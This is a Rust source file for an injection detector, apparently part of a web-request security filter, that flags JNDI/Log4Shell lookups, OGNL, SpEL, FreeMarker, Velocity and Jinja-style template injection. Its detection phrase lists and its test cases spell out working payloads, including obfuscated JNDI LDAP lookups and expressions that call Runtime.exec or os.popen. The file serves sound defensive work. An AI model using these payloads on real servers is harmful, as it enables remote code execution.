//! Expression-language and template injection: JNDI lookups, OGNL / SpEL /
//! EL payloads, and server-side template expressions.

use std::sync::LazyLock;

use super::util::{PhraseSet, find, has, hit};
use crate::{Category, Hit, Kind, Severity, ValueDetector};

pub struct Expression;

/// Things only an expression reaching into the Java runtime says.
static JAVA: LazyLock<PhraseSet> = LazyLock::new(|| {
    PhraseSet::new(&[
        "#_memberaccess", "@ognl.", "ognlcontext", "ognlutil", "getruntime()", "java.lang.processbuilder",
        "processbuilder(", "scriptenginemanager", "t(java.", "t(org.", "t(javax.", "class.forname(",
        "#context[", "#context.", "#context=", "#attr[", "#request[", "#parameters.", "#session[",
        "#application[", "freemarker.template.utility", "?new()", "com.opensymphony.xwork2", "@java.",
        "@org.apache", ".getclassloader()", "urlclassloader", "javax.naming.initialcontext",
        "setmemberaccess(", "classpathxmlapplicationcontext", "filesystemxmlapplicationcontext",
        "groovy.lang.", "\"\".getclass()", "''.getclass()", ".getclass().forname(", "new java.",
        "java.lang.runtime)", "java.lang.runtime@", "java.lang.runtime'", "java.lang.runtime\"",
        "$class.inspect(", "#set($", "<#assign", "org.springframework.cglib", "java.net.url(",
        "@jdk.", "javax.script.", "org.apache.commons.io.ioutils", "java.util.scanner(",
        "springframework.expression", "#root.", "#this.getclass", "redirect:${", "redirect:%{",
        "\".execute()", "'.execute()", "action:${", "action:%{", "redirectaction:${", "redirectaction:%{", ".newinstance()",
    ])
});

/// Python-style reflection used to climb out of a template sandbox.
static TEMPLATE: LazyLock<PhraseSet> = LazyLock::new(|| {
    PhraseSet::new(&[
        "__class__", "__mro__", "__subclasses__", "__globals__", "__builtins__", "__import__", "__base__",
        "__bases__", "__init__", "__getitem__", "__dict__", "|attr(", "_self.env", "registerundefinedfiltercallback",
        "getfilter(", "request.application", "lipsum.", "cycler.", "joiner.", "namespace.", "self._",
        "config.items", "config.__", "get_flashed_messages", "url_for.", "{php}", "smarty.version",
        "import os", "popen(", "system(", "exec(", "range.constructor", "constructor.constructor",
        "process.mainmodule", "global.process", "require(",
    ])
});

/// Undo `${lower:j}`, `${::-j}`, `${env:X:-j}` and friends so that a hidden
/// `jndi:` becomes visible.
fn resolve_lookups(lower: &[u8]) -> Vec<u8> {
    let mut s = lower.to_vec();
    for _ in 0..12 {
        // Innermost `${…}`: one with no `${` inside.
        let Some(open) = (0..s.len().saturating_sub(1)).rev().find(|&i| s[i] == b'$' && s[i + 1] == b'{') else { break };
        let Some(close) = s[open..].iter().position(|&b| b == b'}').map(|p| open + p) else { break };
        let inner = &s[open + 2..close];
        let replacement: Vec<u8> = if let Some(i) = find(inner, b":-") {
            inner[i + 2..].to_vec()
        } else if let Some(rest) = inner.strip_prefix(b"lower:").or_else(|| inner.strip_prefix(b"upper:")) {
            rest.to_vec()
        } else if inner.starts_with(b"jndi:") {
            break;
        } else {
            // An ordinary lookup (`${hostName}`): leave a marker in place.
            b"x".to_vec()
        };
        s.splice(open..=close, replacement);
    }
    s
}

/// An expression of literals and arithmetic only: the classic probe.
fn is_arithmetic_probe(expr: &[u8]) -> bool {
    let e = expr.trim_ascii();
    let has_op = e.iter().any(|b| matches!(b, b'*' | b'+' | b'-' | b'/' | b'%'));
    let digits = e.iter().filter(|b| b.is_ascii_digit()).count();
    has_op
        && digits >= 2
        && e.len() <= 60
        && e.iter().all(|b| b.is_ascii_digit() || matches!(b, b'*' | b'+' | b'-' | b'/' | b'%' | b' ' | b'\'' | b'"' | b'(' | b')' | b'.'))
        && e.first().is_some_and(|b| b.is_ascii_digit() || matches!(b, b'\'' | b'"' | b'('))
}

/// The bodies of template expressions in `s`: `{{…}}`, `${…}`, `#{…}`,
/// `<%=…%>`, `{%…%}`, `*{…}`, `@(…)`.
fn template_bodies(s: &[u8]) -> Vec<(&'static str, &[u8])> {
    let pairs: [(&'static str, &[u8], &[u8]); 7] =
        [("{{", b"{{", b"}}"), ("${", b"${", b"}"), ("#{", b"#{", b"}"), ("<%=", b"<%=", b"%>"), ("{%", b"{%", b"%}"), ("*{", b"*{", b"}"), ("@(", b"@(", b")")];
    let mut out = Vec::new();
    for (label, open, close) in pairs {
        let mut from = 0;
        while let Some(i) = find(&s[from..], open) {
            let start = from + i + open.len();
            let body = &s[start..s.len().min(start + 600)];
            let end = find(body, close).unwrap_or(body.len());
            out.push((label, &body[..end]));
            from = start;
            if out.len() >= 24 {
                return out;
            }
        }
    }
    out
}

impl ValueDetector for Expression {
    fn name(&self) -> &'static str {
        "expression"
    }

    fn applies(&self, kind: Kind) -> bool {
        kind.is_parameter() || kind.is_name() || matches!(kind, Kind::Path | Kind::Header | Kind::Filename | Kind::BodyRaw)
    }

    fn detect(&self, bytes: &[u8], kind: Kind) -> Option<Hit> {
        if bytes.len() < 5 || !bytes.iter().any(|b| matches!(b, b'{' | b'#' | b'@' | b'(' | b'%' | b'<')) {
            return None;
        }
        let head = &bytes[..bytes.len().min(64 * 1024)];
        let mut lower = head.to_ascii_lowercase();

        // JNDI lookups, however the word is spelled.
        if has(&lower, "${") {
            let resolved = resolve_lookups(&lower);
            if has(&lower, "${jndi:") || has(&resolved, "jndi:") && (has(&resolved, "://") || has(&resolved, "jndi:ldap") || has(&resolved, "jndi:rmi") || has(&resolved, "jndi:dns")) {
                return hit(Category::CodeInjection, Severity::Critical, "JNDI lookup (Log4Shell-style)");
            }
        }
        if kind == Kind::BodyRaw {
            // The raw body is covered value by value; only the lookup above
            // is cheap and unambiguous enough to run on all of it.
            return None;
        }

        // `'s'+'t'+'r'` → `str`
        if has(&lower, "'+'") || has(&lower, "\"+\"") {
            lower = String::from_utf8_lossy(&lower).replace("'+'", "").replace("\"+\"", "").replace("' + '", "").into_bytes();
        }
        if let Some(found) = JAVA.first(&lower) {
            // Stack traces and docs mention class names; an expression has
            // call or assignment syntax around them.
            if lower.iter().any(|b| matches!(b, b'(' | b'=' | b'{')) {
                return hit(Category::CodeInjection, Severity::Critical, format!("Java expression reaching the runtime ({found})"));
            }
        }

        // `$\A{…}`, `$\B{…}`: an EL expression written to slip past a `${` filter (Nexus).
        if let Some(i) = find(&lower, b"$\\a{").or_else(|| find(&lower, b"$\\b{")).or_else(|| find(&lower, b"$\\\\a{")).or_else(|| find(&lower, b"$\\\\b{")) {
            let body = &lower[i..lower.len().min(i + 200)];
            let open = body.iter().position(|&b| b == b'{').unwrap_or(0);
            let end = body.iter().position(|&b| b == b'}').unwrap_or(body.len());
            if is_arithmetic_probe(&body[(open + 1).min(end)..end]) || body.contains(&b'(') {
                return hit(Category::Ssti, Severity::Critical, "expression language payload in $\\A{ } form");
            }
        }
        // A JAAS login module that performs a JNDI lookup (Kafka client configs).
        if has(&lower, "jndiloginmodule") && (has(&lower, "ldap:") || has(&lower, "rmi:") || has(&lower, "provider.url")) {
            return hit(Category::CodeInjection, Severity::Critical, "JAAS JndiLoginModule pointing at a remote directory");
        }
        // Velocity and FreeMarker directives that call into Java.
        let velocity = (has(&lower, "#set(") || has(&lower, "#foreach(") || has(&lower, "#if(")) && has(&lower, "$") && (has(&lower, ".invoke(") || has(&lower, ".forname(") || has(&lower, ".getclass(") || has(&lower, ".exec(") || has(&lower, "class.inspect("));
        let freemarker = has(&lower, "freemarker.template.utility") || has(&lower, "?new()") || (has(&lower, "<#assign") || has(&lower, "<#list") || has(&lower, "<#if")) && (has(&lower, "ex(") || has(&lower, "?api") || has(&lower, "exec"));
        if velocity || freemarker {
            return hit(Category::Ssti, Severity::Critical, if velocity { "Velocity directive calling into Java" } else { "FreeMarker directive running code" });
        }

        for (open, body) in template_bodies(&lower) {
            if is_arithmetic_probe(body) && open != "@(" && open != "*{" {
                return hit(Category::Ssti, Severity::Critical, format!("template arithmetic probe in {open} … "));
            }
            if let Some(found) = TEMPLATE.first(body) {
                // `${…}` and `@(…)` also occur in ordinary JavaScript;
                // there only sandbox-escape reflection counts.
                let reflective = found.starts_with("__") || found.contains("constructor") || found.contains("mainmodule") || found.starts_with('|');
                if reflective || matches!(open, "{{" | "{%" | "<%=" | "#{") {
                    return hit(Category::Ssti, Severity::Critical, format!("template expression using {found}"));
                }
            }
        }
        None
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn score(v: &str) -> u32 {
        Expression.detect(v.as_bytes(), Kind::QueryValue).map_or(0, |h| h.severity.score())
    }

    #[test]
    fn attacks() {
        for v in [
            "${jndi:ldap://127.0.0.1/a}",
            "${jndi:dns://${hostName}.x.example.com}",
            "${${lower:j}ndi:${lower:l}dap://x.example/a}",
            "${${::-j}${::-n}${::-d}${::-i}:rmi://x.example/a}",
            "${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap${env:NaN:-:}//x.example/a}",
            "${jndi:ldap://${sys:java.version}.example.com}",
            "%{(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(@java.lang.Runtime@getRuntime().exec('id'))}",
            "(#context=#attr['s'+'t'+'r'+'u'+'t'+'s'+'.'+'v'+'a'+'l'+'u'+'e'+'S'+'t'+'a'+'c'+'k'].context).(#context.setMemberAccess(@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS))",
            "${(#a=@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec(\"id\").getInputStream()))}",
            "redirect:${#a=#context.get('com.opensymphony.xwork2.dispatcher.HttpServletRequest')}",
            "#{T(java.lang.Runtime).getRuntime().exec('id')}",
            "new java.lang.ProcessBuilder(\"id\").start()",
            "''.getClass().forName('java.lang.Runtime')",
            "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}",
            "#set($x=$class.inspect(\"java.lang.Runtime\"))",
            "{{7*7}}",
            "{{228*'98'}}",
            "{{ 3331*3330 }}",
            "${7*7}",
            "#{7*7}",
            "<%= 7*7 %>",
            "{{''.__class__.__mro__[1].__subclasses__()}}",
            "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
            "{{request|attr('application')|attr('__globals__')}}",
            "{{lipsum.__globals__.os.popen('id').read()}}",
            "{% import os %}{{ os.popen('id').read() }}",
            "{{_self.env.registerUndefinedFilterCallback('exec')}}",
        ] {
            assert_eq!(score(v), 5, "{v}");
        }
    }

    #[test]
    fn benign() {
        for v in [
            "{{ user.name }}",
            "{{title}}",
            "Hello ${name}, your total is ${price}",
            "`${a * b} items`",
            "const s = `${count + 1} of ${total}`;",
            "#{color}",
            "{% if user %}hi{% endif %}",
            "java.lang.RuntimeException: boom at org.springframework.web.Foo.bar(Foo.java:10)",
            "java.lang.NullPointerException",
            "see T(n) = O(n log n)",
            "100% {off}",
            "@(mention)",
            "${HOME}/bin",
            "{{ 5 }}",
            "price: {{ item.price * item.qty }}",
        ] {
            assert_eq!(score(v), 0, "{v}");
        }
    }
}
